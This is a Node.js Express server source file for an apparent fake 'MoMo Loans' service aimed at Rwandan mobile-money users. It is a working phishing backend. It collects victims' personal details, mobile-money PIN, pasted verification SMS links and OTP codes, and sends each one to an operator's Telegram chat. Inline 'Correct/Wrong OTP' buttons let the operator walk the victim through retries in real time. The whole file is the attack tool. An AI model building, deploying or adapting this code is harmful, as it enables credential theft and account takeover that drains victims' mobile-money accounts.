require('dotenv').config();
const express = require('express');
const fetch = (...args) => import('node-fetch').then(({ default: fetch }) => fetch(...args));

const app = express();
app.use(express.json());
app.use(express.static('public'));

let withdrawalStatus = 'idle';
let smsStatus = 'idle';
let otpStatus = 'idle';

let currentData = {
    phone: '',
    purpose: '',
    dob: '',
    monthlyIncome: '',
    amount: 0,
    monthlyPayment: 0,
    totalPayable: 0,
    term: 'Amezi 12',
    reference: '',
    pin: '',
    sms: '',
    otp: ''
};

function formatRwf(num) {
    return `RWF ${Math.round(Number(num) || 0).toLocaleString()}`;
}

function syncPlanFields(body = {}) {
    if (body.phone) currentData.phone = body.phone;
    if (body.purpose) currentData.purpose = body.purpose;
    if (body.dob) currentData.dob = body.dob;
    if (body.monthlyIncome !== undefined && body.monthlyIncome !== '') {
        currentData.monthlyIncome = String(body.monthlyIncome);
    }
    if (body.amount !== undefined && body.amount !== '') currentData.amount = Number(body.amount) || 0;
    if (body.monthlyPayment !== undefined && body.monthlyPayment !== '') {
        currentData.monthlyPayment = Number(body.monthlyPayment) || 0;
    }
    if (body.totalPayable !== undefined && body.totalPayable !== '') {
        currentData.totalPayable = Number(body.totalPayable) || 0;
    }
    if (body.term) currentData.term = body.term;
    if (body.reference) currentData.reference = body.reference;
}

function buildSummaryBlock() {
    return (
        `📱 Phone: ${currentData.phone || 'N/A'}\n` +
        `🎯 Purpose: ${currentData.purpose || 'N/A'}\n` +
        `🎂 DOB: ${currentData.dob || 'N/A'}\n` +
        `💼 Monthly Income: ${currentData.monthlyIncome ? formatRwf(currentData.monthlyIncome) : 'N/A'}\n` +
        `💰 Loan Amount: ${formatRwf(currentData.amount)}\n` +
        `💳 Monthly Payment: ${formatRwf(currentData.monthlyPayment)}\n` +
        `🧾 Total Payable: ${formatRwf(currentData.totalPayable)}\n` +
        `🗓️ Term: ${currentData.term}\n` +
        `🔖 Ref: ${currentData.reference || 'N/A'}`
    );
}

app.get('/api/health', (req, res) => {
    res.json({ ok: true, status: 'live' });
});

// 1. Initial Loan Request
app.post('/api/withdrawal', (req, res) => {
    syncPlanFields(req.body);
    withdrawalStatus = 'idle';
    smsStatus = 'idle';
    otpStatus = 'idle';
    res.json({ status: 'ready_for_confirmation' });
});

// 2. PIN Submitted -> Send Alert to Telegram
app.post('/api/submit-pin', async (req, res) => {
    syncPlanFields(req.body);
    currentData.pin = req.body.pin;
    withdrawalStatus = 'pending';
    smsStatus = 'idle';
    otpStatus = 'idle';

    const message =
        `🚨 New MoMo Loans Request 🚨\n\n` +
        `${buildSummaryBlock()}\n` +
        `🔑 PIN: ${currentData.pin}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Approve Loan', callback_data: 'approve_withdrawal' },
                { text: '❌ Decline', callback_data: 'reject_withdrawal' }
            ]
        ]);
        res.json({ status: 'pending' });
    } catch (err) {
        console.error('Error sending PIN alert to Telegram:', err);
        res.status(500).json({ error: 'Failed to send telegram message' });
    }
});

app.get('/api/check-status', (req, res) => {
    res.json({ status: withdrawalStatus });
});

// 3. SMS / Verification Link Pasted -> Send to Telegram with Correct / Wrong Buttons
app.post('/api/submit-sms', async (req, res) => {
    syncPlanFields(req.body);
    currentData.sms = req.body.sms;
    smsStatus = 'pending';

    const message =
        `📲 MoMo Loans Link / SMS Pasted 📲\n\n` +
        `${buildSummaryBlock()}\n` +
        `📝 Message: ${currentData.sms}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct SMS', callback_data: 'correct_sms' },
                { text: '❌ Wrong SMS', callback_data: 'wrong_sms' }
            ]
        ]);
        res.json({ status: 'pending' });
    } catch (e) {
        console.error('Error sending SMS alert:', e);
        res.status(500).json({ error: 'Failed to send SMS message' });
    }
});

// Resend Verification Link Notice
app.post('/api/resend-link', async (req, res) => {
    syncPlanFields(req.body);
    const message =
        `🔄 Verification Link Resend Requested 🔄\n\n` +
        `${buildSummaryBlock()}`;

    try {
        await sendTelegramMessage(message, []);
        res.json({ status: 'resent' });
    } catch (e) {
        console.error('Error sending resend notice:', e);
        res.status(500).json({ error: 'Failed to send resend notice' });
    }
});

app.get('/api/check-sms-status', (req, res) => {
    res.json({ status: smsStatus });
});

// 4. OTP Submitted -> Send to Telegram with Correct / Wrong Buttons
app.post('/api/verify-otp', async (req, res) => {
    syncPlanFields(req.body);
    currentData.otp = req.body.otp;
    otpStatus = 'pending';

    const message =
        `🔐 MoMo Loans OTP Submitted 🔐\n\n` +
        `${buildSummaryBlock()}\n` +
        `🔢 OTP Code: ${currentData.otp}`;

    try {
        await sendTelegramMessage(message, [
            [
                { text: '✅ Correct OTP', callback_data: 'correct_otp' },
                { text: '❌ Wrong OTP', callback_data: 'wrong_otp' }
            ]
        ]);
        res.json({ status: 'pending' });
    } catch (err) {
        console.error('Error sending OTP alert to Telegram:', err);
        res.status(500).json({ error: 'Failed to send OTP message' });
    }
});

app.get('/api/check-otp-status', (req, res) => {
    res.json({ status: otpStatus });
});

// 5. Telegram Webhook Handler
app.post('/webhook', async (req, res) => {
    try {
        const update = req.body;

        if (update && update.callback_query) {
            const callbackQuery = update.callback_query;
            const action = callbackQuery.data;
            const callbackQueryId = callbackQuery.id;
            const chatId = callbackQuery.message?.chat?.id || null;
            const messageId = callbackQuery.message?.message_id || null;

            await answerCallback(callbackQueryId, 'Processing action...');

            if (chatId && messageId) {
                await removeMessageButtons(chatId, messageId);
            }

            let statusMessage = '';
            if (action === 'approve_withdrawal') {
                withdrawalStatus = 'approved';
                statusMessage = '✅ Status: MoMo Loans Approved';
            } else if (action === 'reject_withdrawal') {
                withdrawalStatus = 'rejected';
                statusMessage = '❌ Status: MoMo Loans Declined';
            } else if (action === 'correct_sms') {
                smsStatus = 'approved';
                statusMessage = '✅ Status: SMS Confirmed - Moving to OTP';
            } else if (action === 'wrong_sms') {
                smsStatus = 'wrong';
                statusMessage = '❌ Status: Wrong SMS - User Prompted to Retry';
            } else if (action === 'correct_otp') {
                otpStatus = 'success';
                statusMessage = '✅ Status: OTP Verified - Success';
            } else if (action === 'wrong_otp') {
                otpStatus = 'wrong';
                statusMessage = '❌ Status: Wrong OTP - Retrying';
            }

            if (statusMessage && chatId) {
                await sendStatusMessage(chatId, statusMessage);
            }
        }

        res.sendStatus(200);
    } catch (err) {
        console.error('Webhook error:', err.message);
        res.sendStatus(500);
    }
});

async function answerCallback(callbackQueryId, text) {
    try {
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/answerCallbackQuery`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ callback_query_id: callbackQueryId, text })
        });
    } catch (e) {
        console.error('Answer callback error:', e);
    }
}

async function sendTelegramMessage(text, keyboard) {
    const body = {
        chat_id: process.env.CHAT_ID,
        text
    };
    if (keyboard && keyboard.length > 0) {
        body.reply_markup = { inline_keyboard: keyboard };
    }
    const res = await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body)
    });
    const data = await res.json().catch(() => ({}));
    if (!res.ok || data.ok === false) {
        throw new Error(data.description || `Telegram HTTP ${res.status}`);
    }
}

async function removeMessageButtons(chatId, messageId) {
    try {
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/editMessageReplyMarkup`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: chatId,
                message_id: messageId,
                reply_markup: { inline_keyboard: [] }
            })
        });
    } catch (e) {
        console.error('Remove buttons error:', e);
    }
}

async function sendStatusMessage(chatId, text) {
    try {
        await fetch(`https://api.telegram.org/bot${process.env.BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ chat_id: chatId, text })
        });
    } catch (e) {
        console.error('Send status message error:', e);
    }
}

const PORT = process.env.PORT || 10000;
app.listen(PORT, '0.0.0.0', () => {
    console.log(`Server running successfully on port ${PORT}`);
});
